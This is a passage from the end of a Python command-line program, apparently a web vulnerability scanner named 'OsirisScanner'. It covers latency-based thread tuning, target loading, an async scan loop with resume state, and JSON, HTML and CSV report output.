    return p.parse_args()


# ─────────────────────────────────────────────────────────────
# LATENCY TUNING
# ─────────────────────────────────────────────────────────────
async def measure_latency(url: str) -> float:
    """Measure average round-trip latency to a host.

    Args:
        url: Target URL.

    Returns:
        Average latency in seconds.
    """
    times: list[float] = []
    connector = TCPConnector(ssl=False)
    try:
        async with ClientSession(connector=connector) as session:
            for _ in range(3):
                start = time.time()
                try:
                    async with session.get(
                        url, timeout=ClientTimeout(total=5), ssl=False
                    ) as _:
                        times.append(time.time() - start)
                except Exception:
                    times.append(5.0)
    finally:
        await connector.close()
    return sum(times) / len(times) if times else 1.0


def auto_tune_threads(latency: float, requested: int) -> int:
    """Suggest optimal thread count based on measured latency.

    Args:
        latency: Measured latency in seconds.
        requested: User-requested thread count.

    Returns:
        Tuned thread count.
    """
    if latency < 0.1:
        suggested = min(50, requested)
    elif latency < 0.5:
        suggested = min(30, requested)
    elif latency < 1.0:
        suggested = min(20, requested)
    else:
        suggested = min(10, requested)
    return suggested


# ─────────────────────────────────────────────────────────────
# ENTRY POINT
# ─────────────────────────────────────────────────────────────
async def main() -> None:
    """Main async entry point."""
    args = parse_args()

    # Config
    config = load_config(args.config)

    # CLI overrides
    if args.threads is not None:
        config["threads"] = args.threads
    if args.delay is not None:
        config["delay"] = args.delay
    if args.timeout is not None:
        config["timeout"] = args.timeout
    if args.retries is not None:
        config["retries"] = args.retries
    if args.crawl_depth is not None:
        config["crawl_depth"] = args.crawl_depth
    if args.post_data:
        config["post_data"] = args.post_data

    # Custom headers from CLI
    if args.headers:
        for h in args.headers:
            if ":" in h:
                name, val = h.split(":", 1)
                config.setdefault("extra_headers", {})[name.strip()] = val.strip()

    # Setup
    logger = setup_logging(args.log, args.verbosity)
    out = OutputManager(verbosity=args.verbosity)
    out.print_banner(logo_path=args.logo)

    # Resume state
    state = ScanState()
    if args.resume and state.load():
        out.info(f"Resuming — {len(state.completed)} tasks already done")
        out.findings = state.findings

    # Targets
    targets: list[str] = []
    if args.url:
        targets = [args.url.strip()]
    elif args.list:
        if not os.path.exists(args.list):
            out.error(f"List file not found: {args.list}")
            sys.exit(1)
        targets = [
            line.strip()
            for line in Path(args.list).read_text(encoding="utf-8").splitlines()
            if line.strip() and not line.startswith("#")
        ]

    if not targets:
        out.error("No valid targets.")
        sys.exit(1)

    out.info(f"Targets: {len(targets)} | Threads: {config['threads']} | Timeout: {config['timeout']}s")

    # Latency tuning
    if len(targets) == 1:
        out.info("Measuring network latency…")
        lat = await measure_latency(targets[0])
        tuned = auto_tune_threads(lat, config["threads"])
        if tuned != config["threads"]:
            out.info(f"Latency {lat*1000:.0f}ms → auto-tuned threads: {tuned}")
            config["threads"] = tuned

    # Run scans
    session_kwargs = build_session_kwargs(config, args)
    scanner = OsirisScanner(config, out, logger)
    if args.resume:
        scanner.completed_tasks = state.completed

    async with ClientSession(**session_kwargs) as session:
        for i, url in enumerate(targets, 1):
            if HAS_RICH:
                out.console.rule(
                    f"[bold magenta]Target {i}/{len(targets)}: {url}[/bold magenta]"
                )
            else:
                print(f"\n{'='*62}\nTarget {i}/{len(targets)}: {url}\n{'='*62}")

            try:
                await scanner.scan_target(url, session)
            except KeyboardInterrupt:
                raise
            except Exception as exc:
                out.error(f"Unexpected error on {url}: {exc}")
                logger.exception("Scan error on %s", url)

            # Save state after each target
            state.save(scanner.completed_tasks, out.findings)

    # Summary
    out.findings = [f for f in out.findings]  # deduplicate by identity
    out.print_summary()

    # Reports
    out.save_json(args.output)
    if args.html:
        out.save_html(args.html)
    if args.csv:
        out.save_csv(args.csv)

    state.clear()
    logger.info("Scan complete. %d findings.", len(out.findings))


def run() -> None:
    """CLI entry point with KeyboardInterrupt handling."""
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n\n[!] Interrupted. Partial state saved — use --resume to continue.")
        sys.exit(0)


if __name__ == "__main__":
    run()
